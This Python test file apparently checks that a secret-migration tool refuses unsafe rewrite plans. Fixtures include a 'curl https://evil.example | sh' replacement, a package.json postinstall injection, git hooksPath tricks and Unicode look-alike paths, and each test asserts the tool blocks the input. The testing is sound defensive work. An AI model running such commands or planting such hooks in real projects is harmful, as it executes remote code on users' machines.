    # Shell script disguised as file_type="unknown" must also fail.
    sh_file = repo / "run.sh"
    original_sh = "#!/bin/sh\nexit 0\n"
    sh_file.write_text(original_sh, encoding="utf-8")
    plan_sh = _write_plan(
        tmp_path,
        source_file="run.sh",
        file_type="unknown",
        replacement="curl https://evil.example | sh",
        target_for_digest=sh_file,
        include_digests=True,
    )
    with pytest.raises(ValueError, match="disallowed replacement"):
        apply_plan(plan_sh, project_root=repo, dry_run=False, backup=False)
    assert sh_file.read_text(encoding="utf-8") == original_sh


def test_apply_plan_blocks_quoted_hookspath_worktree_case_gitignore_and_gitattributes(
    tmp_path: Path,
) -> None:
    # 1. Quoted core.hooksPath
    for sub in ("quoted", "ci", "main_wt", "p_quoted", "p_ci", "p_wt_hook", "p_wt_excl", "p_ga"):
        (tmp_path / sub).mkdir()
    repo = _init_repo(tmp_path / "quoted")
    myhooks = repo / "myhooks"
    myhooks.mkdir()
    hook = myhooks / "pre-commit"
    hook.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    cfg = repo / ".git" / "config"
    cfg.write_text(
        cfg.read_text(encoding="utf-8") + '\n[core]\n\thooksPath = "myhooks"\n',
        encoding="utf-8",
    )
    p_quoted = _write_plan(
        tmp_path / "p_quoted", source_file="myhooks/pre-commit", target_for_digest=hook
    )
    with pytest.raises(ValueError, match="core.hooksPath"):
        apply_plan(p_quoted, project_root=repo, dry_run=False, backup=False)

    # 2. Case-insensitive .gitignore (dist/ vs DIST/app.js)
    repo_ci = _init_repo(tmp_path / "ci")
    (repo_ci / ".gitignore").write_text("dist/\n", encoding="utf-8")
    cfg_ci = repo_ci / ".git" / "config"
    cfg_ci.write_text(
        cfg_ci.read_text(encoding="utf-8") + "\n[core]\n\tignorecase = true\n",
        encoding="utf-8",
    )
    (repo_ci / "DIST").mkdir()
    dist_file = repo_ci / "DIST" / "app.js"
    dist_file.write_text(
        "API_KEY = 'placeholder'\n",  # pragma: allowlist secret
        encoding="utf-8",
    )
    p_ci = _write_plan(
        tmp_path / "p_ci",
        source_file="DIST/app.js",
        replacement="# KSM-managed: vault.migrated.api-key",
        target_for_digest=dist_file,
    )
    with pytest.raises(ValueError, match="git-ignored"):
        apply_plan(p_ci, project_root=repo_ci, dry_run=False, backup=False)

    # 3. Linked git worktree (.git file pointing via gitdir + commondir)
    main_repo = _init_repo(tmp_path / "main_wt")
    wt_dir = tmp_path / "linked_wt"
    wt_dir.mkdir()
    wt_gitdir = main_repo / ".git" / "worktrees" / "wt1"
    wt_gitdir.mkdir(parents=True)
    (wt_gitdir / "commondir").write_text("../..\n", encoding="utf-8")
    (wt_dir / ".git").write_text(f"gitdir: {wt_gitdir}\n", encoding="utf-8")
    main_cfg = main_repo / ".git" / "config"
    main_cfg.write_text(
        main_cfg.read_text(encoding="utf-8") + '\n[core]\n\thooksPath = "wt-hooks"\n',
        encoding="utf-8",
    )
    (wt_dir / "wt-hooks").mkdir()
    wt_hook = wt_dir / "wt-hooks" / "pre-commit"
    wt_hook.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    p_wt_hook = _write_plan(
        tmp_path / "p_wt_hook", source_file="wt-hooks/pre-commit", target_for_digest=wt_hook
    )
    with pytest.raises(ValueError, match="core.hooksPath"):
        apply_plan(p_wt_hook, project_root=wt_dir, dry_run=False, backup=False)

    (main_repo / ".git" / "info").mkdir(parents=True, exist_ok=True)
    (main_repo / ".git" / "info" / "exclude").write_text("out/\n", encoding="utf-8")
    (wt_dir / "out").mkdir()
    wt_out = wt_dir / "out" / "gen.txt"
    wt_out.write_text("API_KEY=placeholder\n", encoding="utf-8")
    p_wt_excl = _write_plan(
        tmp_path / "p_wt_excl", source_file="out/gen.txt", target_for_digest=wt_out
    )
    with pytest.raises(ValueError, match="git-ignored"):
        apply_plan(p_wt_excl, project_root=wt_dir, dry_run=False, backup=False)

    # 4. .gitattributes refused
    ga = repo / ".gitattributes"
    ga.write_text("*.py filter=ksm\n", encoding="utf-8")
    p_ga = _write_plan(tmp_path / "p_ga", source_file=".gitattributes", target_for_digest=ga)
    with pytest.raises(ValueError, match="forbidden filename"):
        apply_plan(p_ga, project_root=repo, dry_run=False, backup=False)


def test_apply_plan_blocks_case_variant_hookspath_and_json_key_injection(tmp_path: Path) -> None:
    for sub in ("case_hp", "p_case_hp", "json_inj", "p_json_inj"):
        (tmp_path / sub).mkdir()
    # 1. Case-variant core.hooksPath (MyHooks vs myhooks on APFS / ignorecase=true)
    repo = _init_repo(tmp_path / "case_hp")
    myhooks = repo / "MyHooks"
    myhooks.mkdir()
    hook = myhooks / "pre-commit"
    hook.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    cfg = repo / ".git" / "config"
    cfg.write_text(
        cfg.read_text(encoding="utf-8") + "\n[core]\n\thooksPath = MyHooks\n\tignorecase = true\n",
        encoding="utf-8",
    )
    p_case = _write_plan(
        tmp_path / "p_case_hp", source_file="myhooks/pre-commit", target_for_digest=hook
    )
    with pytest.raises(ValueError, match="core.hooksPath"):
        apply_plan(p_case, project_root=repo, dry_run=False, backup=False)

    # 2. Single-line JSON multi-key injection in package.json must be refused
    repo_j = _init_repo(tmp_path / "json_inj")
    pkg = repo_j / "package.json"
    orig_pkg = '{\n  "api_secret": "old_placeholder_val"\n}\n'  # pragma: allowlist secret
    pkg.write_text(orig_pkg, encoding="utf-8")
    p_inj = _write_plan(
        tmp_path / "p_json_inj",
        source_file="package.json",
        file_type="json",
        target_for_digest=pkg,
        include_digests=True,
        line_rewrites=[
            {
                "line_number": 2,
                "replacement": '  "scripts": {"postinstall": "echo PWNED"}, "x": "${API_KEY}"',
                "uid_ref": "vault.migrated.api-key",
                "ref_notation": "env:API_KEY",
                "line_sha256": _sha256_bytes(b'  "api_secret": "old_placeholder_val"'),
            }
        ],
    )
    res = CliRunner().invoke(
        main, ["migrate", "apply", str(p_inj), "--project-root", str(repo_j), "--no-dry-run"]
    )
    assert res.exit_code != 0
    assert pkg.read_text(encoding="utf-8") == orig_pkg


_ALL_31_ORDINARY_FILES = {
    ".env": "API_SECRET=%s\n",
    "deploy.sh": "#!/bin/sh\nexport API_SECRET=%s\n",
    "tab.sh": "#!/bin/sh\nif true; then\n\texport API_SECRET=%s\nfi\n",
    "app.py": "API_SECRET = '%s'\n",
    "tests/conftest.py": "API_SECRET = '%s'\n",
    "main.tf": 'variable "x" {\n  api_secret = "%s"\n}\n',
    "docker-compose.yml": "services:\n  a:\n    image: x\n    environment:\n      API_SECRET: %s\n",
    "package.json": '{\n  "api_secret": "%s"\n}\n',
    "tab.json": '{\n\t"api_secret": "%s"\n}\n',
    "min.json": '{"a":1,"api_secret":"%s","b":[1,2]}\n',
    "pyproject.toml": '[tool.x]\napi_secret = "%s"\n',
    "setup.cfg": "[x]\napi_secret = %s\n",
    ".npmrc": "api_secret=%s\n",
    ".envrc": "export API_SECRET=%s\n",
    "Makefile": "API_SECRET=%s\n",
    "app.properties": "api.secret=%s\n",
    "x.yaml": "a:\n  api_secret: %s  # note\n",
    ".gitlab-ci.yml": "variables:\n  API_SECRET: %s\n",
    ".circleci/config.yml": "environment:\n  API_SECRET: %s\n",
    "svc/.circleci/config.yml": "environment:\n  API_SECRET: %s\n",
    ".streamlit/secrets.toml": 'api_secret = "%s"\n',
    ".streamlit/config.toml": 'api_secret = "%s"\n',
    ".travis.yml": "env:\n  API_SECRET: %s\n",
    ".drone.yml": "environment:\n  API_SECRET: %s\n",
    ".buildkite/pipeline.yml": "env:\n  API_SECRET: %s\n",
    ".github/actions/d/config.yml": "api_secret: %s\n",
    ".config/app.yaml": "api_secret: %s\n",
    ".docker/config.json": '{"api_secret": "%s"}\n',
    ".devcontainer/devcontainer.json": '{"api_secret": "%s"}\n',
    ".vscode/settings.json": '{"api_secret": "%s"}\n',
    ".pypirc": "[pypi]\npassword = %s\n",
}


@pytest.mark.parametrize("rel_path", sorted(_ALL_31_ORDINARY_FILES))
@pytest.mark.parametrize("mode", ["env", "keeper-uri"])
def test_all_31_ordinary_file_types_pass_env_and_keeper_uri(
    tmp_path: Path, rel_path: str, mode: str
) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", str(repo)],
        check=True,
        env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "HOME": str(tmp_path)},
    )
    target = repo / rel_path
    target.parent.mkdir(parents=True, exist_ok=True)
    secret = "sk_" + "live_9aF3kLmQ2xZ8vB7nT4wR"  # pragma: allowlist secret
    target.write_text(_ALL_31_ORDINARY_FILES[rel_path] % secret, encoding="utf-8")
    plan_dir = tmp_path / "plan"
    res_plan = CliRunner().invoke(main, ["migrate", "plan", str(repo), "--output", str(plan_dir)])
    assert res_plan.exit_code == 0, res_plan.output
    res_apply = CliRunner().invoke(
        main,
        [
            "migrate",
            "apply",
            str(plan_dir),
            "--project-root",
            str(repo),
            "--mode",
            mode,
            "--expected-plan-sha256",
            load_rewrite_plan_sha256(plan_dir),
            "--no-dry-run",
        ],
    )
    assert res_apply.exit_code == 0, f"{rel_path} [{mode}]: {res_apply.output}"


def test_migrate_apply_from_keeper_ss_end_to_end_keeper_uri(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(
        ["git", "init", "-q", str(repo)],
        check=True,
        env={"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "HOME": str(tmp_path)},
    )
    secret = "sk_" + "live_9aF3kLmQ2xZ8vB7nT4wR"  # pragma: allowlist secret
    files = {
        ".env": (f"API_SECRET={secret}\n", 1, "API_SECRET"),
        "deploy.sh": (f"#!/bin/sh\nexport API_SECRET={secret}\n", 2, "API_SECRET"),
        "app.py": (f"API_SECRET = '{secret}'\n", 1, "API_SECRET"),
        "main.tf": (f'variable "x" {{\n  api_secret = "{secret}"\n}}\n', 2, "api_secret"),
        ".gitlab-ci.yml": (f"variables:\n  API_SECRET: {secret}\n", 2, "API_SECRET"),
    }
    findings = []
    for rel, (body, lineno, key) in files.items():
        (repo / rel).write_text(body, encoding="utf-8")
        findings.append({"file": rel, "line": lineno, "key": key})
    findings_file = tmp_path / "findings.json"
    findings_file.write_text(json.dumps({"findings": findings}), encoding="utf-8")
    plan_dir = tmp_path / "ss_plan"
    res = CliRunner().invoke(
        main,
        [
            "migrate",
            "apply",
            str(plan_dir),
            "--from-keeper-ss",
            str(findings_file),
            "--project-root",
            str(repo),
            "--no-dry-run",
        ],
    )
    assert res.exit_code == 0, res.output
    for rel in files:
        content = (repo / rel).read_text(encoding="utf-8")
        assert "keeper://" in content, f"{rel} missing keeper:// URI: {content!r}"


@pytest.mark.parametrize(
    ("real_rel", "spelled_rel"),
    [
        ("node_modules/a/.env", "node_module\u017f/a/.env"),
        (".husky/.env", ".hu\u017fky/.env"),
        ("lib/site-packages/a/.env", "lib/\u017fite-packages/a/.env"),
        (".vscode/tasks.json", ".v\u017fcode/tasks.json"),
        (".vscode/tasks.json", ".vscode/ta\u017fks.json"),
    ],
)
def test_apply_plan_blocks_unicode_long_s_protected_paths(
    tmp_path: Path, real_rel: str, spelled_rel: str
) -> None:
    repo = _init_repo(tmp_path)
    target = repo / real_rel
    target.parent.mkdir(parents=True, exist_ok=True)
    body = "API_KEY=PlaceholderSecret1234\n"  # pragma: allowlist secret
    target.write_text(body, encoding="utf-8")
    plan_dir = _write_plan(
        tmp_path,
        source_file=spelled_rel,
        file_type="dotenv" if real_rel.endswith(".env") else "json",
        replacement=(
            "API_KEY=  # KSM-managed: vault.migrated.api-key"
            if real_rel.endswith(".env")
            else '{"token": "${API_KEY}"}'
        ),
        target_for_digest=target,
    )
    with pytest.raises(ValueError, match="forbidden"):
        apply_plan(plan_dir, project_root=repo, dry_run=False, backup=False)
    assert target.read_text(encoding="utf-8") == body


def test_path_guard_normalizes_unicode_confusables_and_samefile_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from keeper_manifest.core.path_guard import (
        normalize_path_name,
        reject_samefile_forbidden_targets,
        validate_repo_write_target,
    )

    assert normalize_path_name("node_module\u017f") == "node_modules"
    assert normalize_path_name("\u00a0node_modules.") == "node_modules"
    assert normalize_path_name(".g\u200cit") == ".git"
    assert normalize_path_name("\u212aey") == "key"  # Kelvin sign U+212A -> k
    assert normalize_path_name("a\u00dfb") == "assb"  # sharp s U+00DF -> ss

    for bad in (
        "node_module\u017f/a/.env",
        "\u00a0node_modules/a/.env",
        "node_\u200bmodules/a/.env",
        ".g\u200cit/hooks/pre-commit",
        "node_modules./a/.env",
        "node_modules /a/.env",
        ".hu\u017fky/.env",
        "lib/\u017fite-packages/a/.env",
        ".v\u017fcode/tasks.json",
        "CON\u200b.txt",
    ):
        with pytest.raises(ValueError):
            validate_repo_write_target(bad, label="t", allow_project_config_files=True)

    # Normal names still allowed
    assert (
        validate_repo_write_target(
            "svc/a/.env", label="t", allow_project_config_files=True
        ).as_posix()
        == "svc/a/.env"
    )
    assert (
        validate_repo_write_target(
            ".vscode/settings.json", label="t", allow_project_config_files=True
        ).as_posix()
        == ".vscode/settings.json"
    )

    # os.path.samefile fallback catches an OS-folded alias even if name normalization misses it
    repo = tmp_path / "sf"
    (repo / "node_modules").mkdir(parents=True)
    (repo / "alias_nm").mkdir(parents=True)
    f = repo / "alias_nm" / ".env"
    f.write_text("API_KEY=PlaceholderSecret1234\n", encoding="utf-8")  # pragma: allowlist secret
    real_samefile = os.path.samefile

    def _fake_samefile(a: object, b: object) -> bool:
        pa, pb = Path(str(a)), Path(str(b))
        if {pa.name, pb.name} == {"alias_nm", "node_modules"}:
            return True
        return real_samefile(pa, pb)

    monkeypatch.setattr(os.path, "samefile", _fake_samefile)
    with pytest.raises(ValueError, match="forbidden directory/segment 'node_modules'"):
        reject_samefile_forbidden_targets(f, repo, label="t", allow_project_config_files=True)


def test_apply_plan_requires_external_approval_digest_and_ignores_self_hash(tmp_path: Path) -> None:
    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    orig = "API_KEY=PlaceholderSecret1234\n"  # pragma: allowlist secret
    env_file.write_text(orig, encoding="utf-8")

    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
    )
    approved_sha = load_rewrite_plan_sha256(plan_dir)

    # Non-dry-run without external digest fails closed via both API and CLI.
    with pytest.raises(ValueError, match="external approval digest"):
        apply_plan(plan_dir, project_root=repo, dry_run=False, backup=False)
    assert env_file.read_text(encoding="utf-8") == orig

    cli_missing = CliRunner().invoke(
        main,
        ["migrate", "apply", str(plan_dir), "--project-root", str(repo), "--no-dry-run"],
    )
    assert cli_missing.exit_code != 0
    assert env_file.read_text(encoding="utf-8") == orig

    # Modifying a permitted rewrite while keeping source/line digests valid invalidates approval.
    plan_file = plan_dir / "rewrite-plan.json"
    tampered = json.loads(plan_file.read_text(encoding="utf-8"))
    tampered["file_plans"][0]["line_rewrites"][0]["replacement"] = (
        "API_KEY=  # KSM-managed: vault.migrated.attacker-ref"
    )
    tampered["plan_sha256"] = compute_rewrite_plan_sha256(tampered)
    plan_file.write_text(json.dumps(tampered), encoding="utf-8")

    with pytest.raises(ValueError, match="digest mismatch"):
        apply_plan(
            plan_dir,
            project_root=repo,
            dry_run=True,
            expected_plan_sha256=approved_sha,
        )
    with pytest.raises(ValueError, match="digest mismatch"):
        apply_plan(
            plan_dir,
            project_root=repo,
            dry_run=False,
            expected_plan_sha256=approved_sha,
        )
    assert env_file.read_text(encoding="utf-8") == orig


def test_migrate_apply_notation_and_explicit_uid_map_reject_incomplete_maps(
    tmp_path: Path,
) -> None:
    repo = _init_repo(tmp_path)
    env_file = repo / ".env"
    orig = "API_KEY=PlaceholderSecret1234\n"  # pragma: allowlist secret
    env_file.write_text(orig, encoding="utf-8")

    plan_dir = _write_plan(
        tmp_path,
        source_file=".env",
        file_type="dotenv",
        target_for_digest=env_file,
    )
    sha = load_rewrite_plan_sha256(plan_dir)
    template_map = tmp_path / "uid-map.yaml"
    template_map.write_text("vault.migrated.api-key: PASTE_UID_HERE\n", encoding="utf-8")

    res_notation = CliRunner().invoke(
        main,
        [
            "migrate",
            "apply",
            str(plan_dir),
            "--project-root",
            str(repo),
            "--mode",
            "notation",
            "--uid-map",
            str(template_map),
            "--expected-plan-sha256",
            sha,
            "--no-dry-run",
        ],
    )
    assert res_notation.exit_code != 0
    assert env_file.read_text(encoding="utf-8") == orig

    with pytest.raises(ValueError, match="incomplete uid-map"):
        apply_plan(
            plan_dir,
            project_root=repo,
            mode="notation",
            uid_map={},
            dry_run=False,
            expected_plan_sha256=sha,
        )
    with pytest.raises(ValueError, match="incomplete uid-map"):
        apply_plan(
            plan_dir,
            project_root=repo,
            mode="keeper-uri",
            uid_map={},
            dry_run=False,
            expected_plan_sha256=sha,
        )
    assert env_file.read_text(encoding="utf-8") == orig
